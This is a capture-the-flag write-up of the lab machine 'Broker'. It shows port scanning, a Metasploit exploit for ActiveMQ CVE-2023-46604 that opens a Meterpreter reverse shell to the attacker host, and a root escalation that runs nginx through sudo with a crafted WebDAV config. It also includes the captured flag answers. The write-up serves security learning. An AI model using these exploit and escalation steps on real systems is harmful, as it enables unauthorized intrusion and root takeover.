>[!tldr] Broker is an #easy difficulty #Linux machine hosting a version of `Apache ActiveMQ`. Enumerating the version of `Apache ActiveMQ` shows that it is vulnerable to `Unauthenticated Remote Code Execution`, which is leveraged to gain user access on the target. Post-exploitation enumeration reveals that the system has a `sudo` misconfiguration allowing the `activemq` user to execute `sudo /usr/sbin/nginx`, which is similar to the recent `Zimbra` disclosure and is leveraged to gain `root` access.

# Guided Mode

## Task 1. `Which open TCP port is running the ActiveMQ service?`
1. I decided to try `rustscan` instead of nmap
```shell
❯ rustscan -a 10.129.111.55
.----. .-. .-. .----..---.  .----. .---.   .--.  .-. .-.
| {}  }| { } |{ {__ {_   _}{ {__  /  ___} / {} \ |  `| |
| .-. \| {_} |.-._} } | |  .-._} }\     }/  /\  \| |\  |
`-' `-'`-----'`----'  `-'  `----'  `---' `-'  `-'`-' `-'
<SNIP>
PORT      STATE SERVICE     REASON
22/tcp    open  ssh         syn-ack
80/tcp    open  http        syn-ack
1883/tcp  open  mqtt        syn-ack
5672/tcp  open  amqp        syn-ack
8161/tcp  open  patrol-snmp syn-ack
41701/tcp open  unknown     syn-ack
61613/tcp open  unknown     syn-ack
61614/tcp open  unknown     syn-ack
61616/tcp open  unknown     syn-ack

```

2. I then ran `-- -sCV` to use nmap scripts and find version
```shell
❯ rustscan -a 10.129.111.55 -p 80,1883,5672,8161,41701,61613,61614,61616 -- -sCV
<SNIP>
PORT      STATE SERVICE    REASON  VERSION
80/tcp    open  http       syn-ack nginx 1.18.0 (Ubuntu)
|_http-server-header: nginx/1.18.0 (Ubuntu)
|_http-title: Error 401 Unauthorized
| http-auth:
| HTTP/1.1 401 Unauthorized\x0D
|_  basic realm=ActiveMQRealm
1883/tcp  open  mqtt       syn-ack
| mqtt-subscribe:
|   Topics and their most recent payloads:
|_    ActiveMQ/Advisory/Consumer/Topic/#:
5672/tcp  open  amqp?      syn-ack
|_amqp-info: ERROR: AQMP:handshake expected header (1) frame, but was 65
| fingerprint-strings:
|   DNSStatusRequestTCP, DNSVersionBindReqTCP, GetRequest, HTTPOptions, RPCCheck, RTSPRequest, SSLSessionReq, TerminalServerCookie:
|     AMQP
|     AMQP
|     amqp:decode-error
|_    7Connection from client using unsupported AMQP attempted
8161/tcp  open  http       syn-ack Jetty 9.4.39.v20210325
|_http-server-header: Jetty(9.4.39.v20210325)
| http-auth:
| HTTP/1.1 401 Unauthorized\x0D
|_  basic realm=ActiveMQRealm
|_http-title: Error 401 Unauthorized
41701/tcp open  tcpwrapped syn-ack
61613/tcp open  stomp      syn-ack Apache ActiveMQ
```
- *None of these are the answer... They are all connected to ActiveMQ but all are different services.*
```shell
61616/tcp open  apachemq   syn-ack ActiveMQ OpenWire transport 5.15.15
```
- **Task 1:** `61616`

## Task 2. `What is the version of the ActiveMQ service running on the box?`
1. We can take the rustscan scan from the previous question
```shell
61616/tcp open  apachemq   syn-ack ActiveMQ OpenWire transport 5.15.15
```
- **Task 2:** `5.15.15`

## Task 3. `What is the 2023 CVE-ID for a remote code execution vulnerability in the ActiveMQ version running on Broker?`
1. I will now use `msfconsole` to search for CVEs
```shell
msf > search activemq

Matching Modules
================

   #   Full Name                                                 Disclosure Date  Rank       Check  Name
   -   ---------                                                 ---------------  ----       -----  ----
   0   exploit/multi/http/apache_activemq_upload_jsp             2016-06-01       excellent  No     ActiveMQ web shell upload
   1     \_ target: Java Universal                               .                .          .      .
   2     \_ target: Linux                                        .                .          .      .
   3     \_ target: Windows                                      .                .          .      .
   4   exploit/windows/http/apache_activemq_traversal_upload     2015-08-19       excellent  Yes    Apache ActiveMQ 5.x-5.11.1 Directory Traversal Shell Upload
   5   auxiliary/scanner/http/apache_activemq_traversal          .                normal     No     Apache ActiveMQ Directory Traversal
   6   auxiliary/scanner/http/apache_activemq_source_disclosure  .                normal     No     Apache ActiveMQ JSP Files Source Disclosure
   7   exploit/multi/http/apache_activemq_jolokia_rce            2026-04-29       excellent  Yes    Apache ActiveMQ RCE via Jolokia addNetworkConnector
   8     \_ target: Windows                                      .                .          .      .
   9     \_ target: Linux                                        .                .          .      .
   10    \_ target: Unix                                         .                .          .      .
   11  exploit/multi/misc/apache_activemq_rce_cve_2023_46604     2023-10-27       excellent  Yes    Apache ActiveMQ Unauthenticated Remote Code Execution
   12    \_ target: Windows                                      .                .          .      .
   13    \_ target: Linux
```
- **Task 3:** `CVE-2023-46604`

## Task 4. `What user is the ActiveMQ service running as on Broker?`
1. After running the exploit module I check the username with `getuid`
```shell
msf exploit(multi/misc/apache_activemq_rce_cve_2023_46604) > run
[*] Started reverse TCP handler on 10.10.14.108:4444
[*] 10.129.111.55:61616 - Running automatic check ("set AutoCheck false" to disable)
[+] 10.129.111.55:61616 - The target appears to be vulnerable. Apache ActiveMQ 5.15.15
[*] 10.129.111.55:61616 - Using URL: http://10.10.14.108:8088/2Cs8xyTDMlg
[*] 10.129.111.55:61616 - Sent ClassPathXmlApplicationContext configuration file.
[*] 10.129.111.55:61616 - Sent ClassPathXmlApplicationContext configuration file.
[*] Sending stage (3106788 bytes) to 10.129.111.55
[*] Meterpreter session 1 opened (10.10.14.108:4444 -> 10.129.111.55:58448) at 2026-12-07 13:35:51 -0500
[*] 10.129.111.55:61616 - Server stopped.

meterpreter > getuid
Server username: activemq
```
- **Task 4:** `activemq`

## User Flag
1. Since I already have a meterpreter session I can use `shell` and get a shell. Then i enumerated and found `user.txt`
```shell
meterpreter > shell
Process 1430 created.
Channel 2 created.
cat /home/activemq/user.txt
4805e599e822aa200980e7f66e6a954c
```

## Task 6. `What is the full path of the binary that the activemq user can run as any other user with sudo?`
1. In order to find what our user can run as sudo I run `sudo -l`
```shell
activemq@broker:~$ sudo -l
sudo -l
Matching Defaults entries for activemq on broker:
    env_reset, mail_badpass,
    secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin,
    use_pty

User activemq may run the following commands on broker:
    (ALL : ALL) NOPASSWD: /usr/sbin/nginx
```

## Task 7. `Which nginx directive can be used to define allowed WebDAV methods?`
1. For this I tried using `grep` but eventually gave up and just searched it on the internet
	- **Task 7:** `dav_methods`

## Task 8. `Which HTTP method is used to write files via the WebDAV protocol?`
1. I also used the web search to find this
	- **Task 8:** `PUT`

## Task 9. `Which flag is used to set a custom nginx configuration by specifying a file?`
1. I also used the web search to find this
	- **Task 9:** `-c`

## Root Flag
1. We can use the previous questions to build on where we should go. All signs are pointing to `nginx` and configuring a file. `GTFObins` was a great place to show how this should work.
	- https://gtfobins.org/gtfobins/nginx/
```nginx
cat >/tmp/tmp.5umsSdZOiE/nginx-hacked.conf <<EOF
user root;
http {
  server {
    listen 1337;
    root /;
    autoindex on;
    dav_methods PUT;
  }
}
events {}
EOF

sudo nginx -c /tmp/tmp.5umsSdZOiE/nginx-hacked.conf
```
- I had to modify the last line to include `sudo`

2. Then in the browser you can search through the directories as root with `http://10.129.230.87:1337/root/root.txt`
	- **Root Flag:** `5e85fd0d5027be93d0100d03d5786351`

